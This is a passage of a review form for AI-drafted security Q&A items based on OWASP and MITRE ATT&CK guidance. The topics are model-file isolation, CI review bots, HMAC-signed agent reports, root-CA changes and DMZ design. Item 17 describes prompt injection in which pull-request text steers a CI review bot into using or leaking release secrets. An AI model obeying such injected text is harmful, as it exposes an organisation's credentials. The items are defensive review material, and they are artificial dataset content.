- FLAG: same document as cyber-modelfile-001, cyber-modelfile-001-r2 (same split group)


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- Topic: third-party models evaluated in an isolated worker.
- Primary source: [Secure AI Model Ops Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Secure_AI_Model_Ops_Cheat_Sheet.md) (OWASP, pinned commit `7af0ef1b745f`, record `3d95511ba908…`). Ctrl+F claim 1: "Malicious Model Files: A `.pt` or `.pkl` file embedded with malware is uploaded to a pipeline and executed during deserialization.".

- Why this page is reused (checker flag): `cyber-modelfile-001-r2` covers loading an untrusted pickle on a shared server with credentials (insecure); this one is the isolated-evaluation setup (secure).

- Not backed by a quote (judge this yourself): "A model that runs code in your worker finds no credentials there" follows from the stated setup.
- Concern: Secure as described.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): secure · yes = problem · no.

### Question

Before we use a third-party model, our pipeline downloads it into an isolated evaluation worker that has no network egress and no platform credentials, runs the conversion and evaluation jobs there, and wipes the worker afterwards. Only models whose signature we verify are promoted, and our production inference endpoint uses its own credentials, scoped to that one model and endpoint. Could a malicious model file reach our production credentials during evaluation?

### Answer

No, not as described. The Secure AI Model Ops cheat sheet names malicious model files, such as a `.pt` or `.pkl` file that runs code during deserialization, as a real threat, which is why where you load a model matters. Its runtime-isolation guidance is what you do: run untrusted evaluation, fine-tuning and conversion jobs in sandboxes or isolated workers with restricted network egress, clear temporary files and caches between jobs, and keep model-serving credentials scoped to the specific model, endpoint and environment. A model that runs code in your worker finds no credentials there and no network to send anything out. The guide also recommends signing model binaries, which your promotion step checks.

Keep it that way:
- Keep the worker free of mounted secrets, cloud metadata access and shared volumes.
- Watch for workers that try to reach the network or metadata endpoints; the guide asks you to monitor such attempts.

Test: in the evaluation worker, run a harmless test file that tries to read environment variables, reach the cloud metadata address and open an outbound connection; confirm it finds no credentials and every connection fails.

### Claims to check against the source

1. **Claim:** Malicious model files
   **Source says:** "Malicious Model Files: A `.pt` or `.pkl` file embedded with malware is uploaded to a pipeline and executed during deserialization."

2. **Claim:** Isolated workers with restricted egress
   **Source says:** "Run untrusted model evaluation, fine-tuning, and conversion jobs in sandboxes or isolated workers with restricted network egress."

3. **Claim:** Clear between jobs
   **Source says:** "Clear model inputs, outputs, temporary files, caches, and accelerator memory between jobs where the runtime supports it."

4. **Claim:** Scoped serving credentials
   **Source says:** "Keep model-serving credentials scoped to the specific model, endpoint, and environment rather than sharing broad platform credentials."

5. **Claim:** Sign model binaries
   **Source says:** "Sign model binaries with digital signatures."

6. **Claim:** Monitor metadata access attempts
   **Source says:** "Monitor runtime isolation failures, unexpected device access, cross-namespace network traffic, and attempts to access metadata endpoints."

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: The verdict fits the specific question about production credentials during evaluation. The isolated worker has neither those credentials nor network egress, and the answer identifies mounts and metadata access as boundaries to maintain. [OWASP Secure AI Model Ops](https://cheatsheetseries.owasp.org/cheatsheets/Secure_AI_Model_Ops_Cheat_Sheet.html)
```

---

## 17. cyber-ciagent-001

**ai_security / intermediate / explanation**  ·  checks: **FLAG**

Source: [Secure Coding with AI Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.md)  ·  license: CC-BY-SA-4.0

- FLAG: same document as cyber-aipkgverify-001 (same split group)


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: AI review bot running inside the release job.
- Primary source: [Secure Coding with AI Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.md) (OWASP, pinned commit `7af0ef1b745f`, record `a5cc74a33c2d…`). Ctrl+F claim 1: "Review bots and CI runners (e.g. `claude-code-action`, Copilot review) act on PR content with access to org secrets. A malicious PR can trigger the CI agent to exfiltrate secrets or modify the build pipeline.".

- Why this page is reused (checker flag): `cyber-aipkgverify-001` covers checking packages an AI assistant suggests; this one covers CI review bots and their credentials.

- Not backed by a quote (judge this yourself): "Anyone who can push a branch, or get text into a PR the bot reads, can try to steer it" (reasoning).
- Concern: Partial; you may judge it insecure.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): partial · yes = safe · no.

### Question

Our AI review bot runs on every pull request. For pull requests from forks, it runs in a separate job with only a token that can post comments. For pull requests from our own branches, it runs inside our release job, which holds the npm publish token and a deploy key, so it can "fix release issues" directly. Is our review bot set up safely?

### Answer

No, only half of it is. The fork setup matches the Secure Coding with AI cheat sheet: review bots act on PR content, so a malicious PR can try to steer them, and the guide asks you to scope their credentials to the minimum and run them in isolated environments with no production secrets. A comment-only token in a separate job does that. The internal setup doesn't: the guide says review bots should not have deploy keys or write access to secrets, yet yours shares a job with the npm publish token and a deploy key. Anyone who can push a branch, or get text into a PR the bot reads, can try to steer it into using them.

Fix it:
- Run the bot for internal PRs in its own job with the same comment-only token.
- Keep publishing and deploying in separate jobs that need human approval and never feed PR text to an agent.
- Record the bot's actions and alert on unexpected file changes, network calls or secret access.

Test: open an internal test PR whose description asks the bot to print or use the npm token, and confirm the bot's job has no such token to use; confirm releases still publish from the protected job.

### Claims to check against the source

1. **Claim:** Review bots act on PR content with secrets
   **Source says:** "Review bots and CI runners (e.g. `claude-code-action`, Copilot review) act on PR content with access to org secrets. A malicious PR can trigger the CI agent to exfiltrate secrets or modify the build pipeline."

2. **Claim:** Minimum credentials; no deploy keys
   **Source says:** "Scope CI agent credentials to the minimum required permissions. Review bots should not have deploy keys or write access to secrets."

3. **Claim:** Isolated environments
   **Source says:** "Run CI agents in isolated environments with no access to production secrets or credentials beyond what the specific job requires."

4. **Claim:** Monitor the agent
   **Source says:** "Monitor for unexpected file modifications, network calls, or secret access patterns."

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Keep the partial verdict and move internal PR review out of the release job. Replace the test asking the bot to print or use a real npm token. Use a dummy canary or a permissions check in a disposable job to verify that the reviewer cannot access release credentials. Confirm the protected release still works separately. [OWASP Secure Coding with AI](https://cheatsheetseries.owasp.org/cheatsheets/Secure_Coding_with_AI_Cheat_Sheet.html)
```

---

## 18. cyber-agenthmac-001

**ai_security / advanced / explanation**  ·  checks: **FLAG**

Source: [Verifying Third Party Agent Execution Evidence Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Verifying_Third_Party_Agent_Execution_Evidence_Cheat_Sheet.md)  ·  license: CC-BY-SA-4.0

- FLAG: same document as cyber-agentevidence-001 (same split group)


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- Topic: vendor agent reports tagged with a shared HMAC key.
- Primary source: [Verifying Third Party Agent Execution Evidence Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Verifying_Third_Party_Agent_Execution_Evidence_Cheat_Sheet.md) (OWASP, pinned commit `7af0ef1b745f`, record `6c213a962d43…`). Ctrl+F claim 1: "Public-key verification does not require the signing secret. By contrast, everyone holding the shared secret needed to verify a message authentication code can also create one. Such a record cannot independently attribute authorship between those key holders.".

- Why this page is reused (checker flag): `cyber-agentevidence-001` covers trusting a vendor's own signed log of a run; this one covers why a shared HMAC key cannot attribute authorship, plus freshness.

- Not backed by a quote (judge this yourself): Nothing beyond the proposed test.
- Concern: Partial: integrity holds; attribution and completeness do not.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): partial · yes = safe · no.

### Question

A vendor's AI agent runs jobs in our cloud account and sends us a report after each run. Each report carries an HMAC-SHA256 tag computed with a key the vendor shared with us, and our verifier confirms the tag. Does a valid tag prove that the vendor's agent wrote the report and that it reflects what actually happened?

### Answer

No, it proves less than that. A valid tag shows the report wasn't changed after someone holding the key computed it. The Verifying Third Party Agent Execution Evidence cheat sheet points out the limit: everyone who holds the shared secret needed to verify a MAC can also create one, so the tag can't attribute authorship between the key holders, you and the vendor included. Nor does it show that the events happened or that none were left out; without independent evidence, those remain the supplier's claims.

Fix it:
- Ask for public-key signatures, verified with a key or certificate root you trust independently of the report.
- For freshness, send a nonce and require it to be signed with the report; a timestamp the vendor writes is its own assertion.
- Reconcile reports with events an observer you control saw, such as your cloud audit logs for the actions the agent says it took.

Test: change one byte of a report and confirm verification fails; then compare a sample report's listed actions with your own audit log for the same window and record any differences.

### Claims to check against the source

1. **Claim:** Shared MAC keys cannot attribute authorship
   **Source says:** "Public-key verification does not require the signing secret. By contrast, everyone holding the shared secret needed to verify a message authentication code can also create one. Such a record cannot independently attribute authorship between those key holders."

2. **Claim:** Supplier assertion without independent evidence
   **Source says:** "The supplier claims the property, but independent evidence is missing."

3. **Claim:** Timestamps and nonces
   **Source says:** "A timestamp written by the supplier is a supplier assertion. To check freshness, send a fresh, unpredictable challenge value (a nonce) and require it to be signed together with the execution claims."

4. **Claim:** Independent observer
   **Source says:** "Identify an observer that obtains event data independently of the component's own reports."

5. **Claim:** Independently configured trust
   **Source says:** "Use a maintained verifier with trusted signer identities, keys or certificate roots, and permitted algorithms configured independently of the record."

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: Either shared-key holder can produce a valid tag. The answer correctly treats signer attribution, freshness, and independent evidence of what happened as separate checks. [OWASP execution-evidence guidance](https://cheatsheetseries.owasp.org/cheatsheets/Verifying_Third_Party_Agent_Execution_Evidence_Cheat_Sheet.html)
```

---

## 19. cyber-rootca-001

**cryptography / advanced / uncertainty**  ·  checks: **OK**

Source: [MITRE ATT&CK DET0056 Detection Strategy for Subvert Trust Controls via Install Root Certificate.](https://attack.mitre.org/detectionstrategies/DET0056)  ·  license: LicenseRef-MITRE-ATTACK

Pinned release: ATT&CK v20.1 (attack-stix-data tag v20.1, commit f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7)

Copyright: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation.

License (word for word from the pinned LICENSE.txt, sha256 738144f7fb05…): The MITRE Corporation (MITRE) hereby grants you a non-exclusive, royalty-free license to use ATT&CK® for research, development, and commercial purposes. Any copy you make for such purposes is authorized provided that you reproduce MITRE's copyright designation and this license in any such copy.

Full license and disclaimers: https://raw.githubusercontent.com/mitre-attack/attack-stix-data/f59b03ecf828579d5f9e93683ce25b7e2e5fd9d7/LICENSE.txt  ·  terms of use: https://attack.mitre.org/resources/legal-and-branding/terms-of-use/


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- **Revision 1 drafted (2026-12-03)** after your fix request recorded in the box below: `batch9_linux_network_ai_fixes.jsonl`. Review it in `batch9_review_form_2026-12-03_fixes.md`.
- Topic: new root CA added by configuration management.
- Primary source: [MITRE ATT&CK DET0056 Detection Strategy for Subvert Trust Controls via Install Root Certificate.](https://attack.mitre.org/detectionstrategies/DET0056) (MITRE ATT&CK v20.1, record `31038d23a7e7…`). Ctrl+F claim 1: "Detection of unexpected additions or modifications to system-wide certificate stores or execution of commands adding certificates to trusted stores.".

- Not backed by a quote (judge this yourself): That a trusted root lets its key holder intercept TLS (general PKI knowledge, not in the record).
- Concern: Can't-tell verdict.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): not enough info · yes = problem · —.

### Question

auditd on a Linux build server shows a new file `corp-proxy-2026.crt` written to `/usr/local/share/ca-certificates/` and `update-ca-certificates` run right after, both by our configuration-management service account during its scheduled run. The certificate's subject is "Corp Proxy CA 2026"; our current TLS-inspection proxy uses "Corp Proxy CA 2024". Has someone planted a root certificate so they can intercept this server's TLS traffic?

### Answer

I can't tell yet. ATT&CK's detection strategy for this watches Linux certificate stores, such as `/usr/local/share/ca-certificates`, and runs of `update-ca-certificates`, and treats additions outside the expected admin accounts as suspicious. The account here is the expected one, but a new trusted root is powerful: whoever holds its private key can issue certificates this server will accept for any site, and so read or alter its TLS traffic through a proxy. A planned move to a 2026 proxy CA would look exactly like this; so would a change to your configuration code by someone who shouldn't make it.

To answer, I would need:
- The change in your configuration repository that added the certificate: who made it, who reviewed it, and whether a proxy CA rotation is planned.
- The certificate's fingerprint compared with the one your network team issued.
- Whether other servers received it.

Test, for triage: compare the fingerprint with the network team's record and trace the commit. If either doesn't match, remove the certificate, run `update-ca-certificates` again, and investigate the configuration change.

### Claims to check against the source

1. **Claim:** Linux certificate store changes
   **Source says:** "Detection of unexpected additions or modifications to system-wide certificate stores or execution of commands adding certificates to trusted stores."

2. **Claim:** Monitored paths
   **Source says:** "File modifications under /etc/ssl/certs, /usr/local/share/ca-certificates, or /etc/pki/ca-trust/source/anchors"

3. **Claim:** update-ca-certificates runs
   **Source says:** "Execution of update-ca-certificates or trust anchor modification commands"

4. **Claim:** Expected admin accounts
   **Source says:** "AdminAccounts: Expected user accounts with privileges to install root certificates; anomalies outside this context are suspicious."

5. **Claim:** Baseline of trusted roots
   **Source says:** "TrustedRootHashList: Baseline list of root certificate hashes; defenders can tune based on organizational certificate policies."

### Your review

```
DECISION: fix
ACCURACY: 
EVIDENCE: 
CLARITY: 
NOTES: Keep “not enough info.” Limit the trust claim to clients that actually use the modified store and accept that CA chain. Installing a trust anchor alone does not establish interception or show where traffic flowed. Verify the fingerprint through an independent channel, preserve the certificate and deployment evidence, and coordinate rollback if the change is unauthorized. [MITRE DET0056](https://attack.mitre.org/detectionstrategies/DET0056/) · [RFC 5280 trust-anchor rules](https://www.rfc-editor.org/rfc/rfc5280.html#section-6.1.1)
```

---

## 20. cyber-segmentdmz-001

**network_security / beginner / explanation**  ·  checks: **FLAG**

Source: [Network Segmentation Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Network_Segmentation_Cheat_Sheet.md)  ·  license: CC-BY-SA-4.0

- FLAG: same document as cyber-segment-001, cyber-segment-001-r2 (same split group)


- Status: AI-generated draft (Claude, 2026-12-03), pending your review.
- Topic: outbound-only DMZ for mail and webhooks.
- Primary source: [Network Segmentation Cheat Sheet](https://github.com/OWASP/CheatSheetSeries/blob/7af0ef1b745f1a38ce905c00c5a592d5b3a515a9/cheatsheets/Network_Segmentation_Cheat_Sheet.md) (OWASP, pinned commit `7af0ef1b745f`, record `8a2efa523d9c…`). Ctrl+F claim 1: "a segment for hosting services that are inaccessible from the Internet, but have access to external networks (the firewall does not contain any rules for allowing traffic from external networks).".

- Why this page is reused (checker flag): `cyber-segment-001-r2` covers a direct firewall rule from one service to another service's database (insecure); this one covers an outbound-only DMZ (secure).

- Not backed by a quote (judge this yourself): The webhook point (customers choose the URLs) is reasoning, not from this sheet.
- Concern: Secure as described.
- Test in the answer: proposed; Claude did not run it.
- Suggested verdict label (Claude draft, pending you): secure · yes = safe · yes.

### Question

Our outbound email relay and the worker that sends webhooks to customers' URLs sit in their own DMZ segment. The edge firewall has no rule letting traffic in from the internet to that segment; the two services can make outbound connections to the internet, and they accept jobs only from our application servers in the middleware zone, on one port each. Our public website sits in a separate inbound DMZ behind a WAF. Is this a sound place for these two services?

### Answer

Yes, this matches the outgoing DMZ the Network Segmentation cheat sheet describes: a segment for services that can't be reached from the internet but can reach external networks, with no firewall rules allowing traffic in from outside. Email relays and webhook senders only need to call out, so they belong there rather than in the inbound DMZ, which the guide reserves for internet-facing services behind a WAF. Accepting jobs only from your application servers on fixed ports is the kind of interservice rule it asks you to define explicitly.

Keep it that way:
- Write these rules into your documented firewall policy, so later access requests are compared with a known baseline.
- Since the webhook worker calls URLs that customers choose, keep it from reaching your internal networks and cloud metadata, so a customer can't point it at your own systems.

Test: from the internet, try to connect to both services and confirm the edge firewall drops the attempts; from the webhook worker, try to reach a middleware or backend address and confirm it's blocked, while a request to an external test URL succeeds.

### Claims to check against the source

1. **Claim:** Outgoing DMZ
   **Source says:** "a segment for hosting services that are inaccessible from the Internet, but have access to external networks (the firewall does not contain any rules for allowing traffic from external networks)."

2. **Claim:** Inbound DMZ behind a WAF
   **Source says:** "a segment for hosting services and applications accessible from the Internet, they must be protected by WAF;"

3. **Claim:** Define interservice firewall policy
   **Source says:** "It is important to define a firewall policy for such interactions."

4. **Claim:** Documented policy
   **Source says:** "The organization must define a "paper" policy that describes firewall rules and basic allowed network access."

### Your review

```
DECISION: approve
ACCURACY: 5
EVIDENCE: 5
CLARITY: 5
NOTES: An outbound DMZ fits the email relay and webhook worker described. The answer also addresses the specific risk that customer-selected webhook destinations could reach internal services. [OWASP Network Segmentation](https://cheatsheetseries.owasp.org/cheatsheets/Network_Segmentation_Cheat_Sheet.html)
```
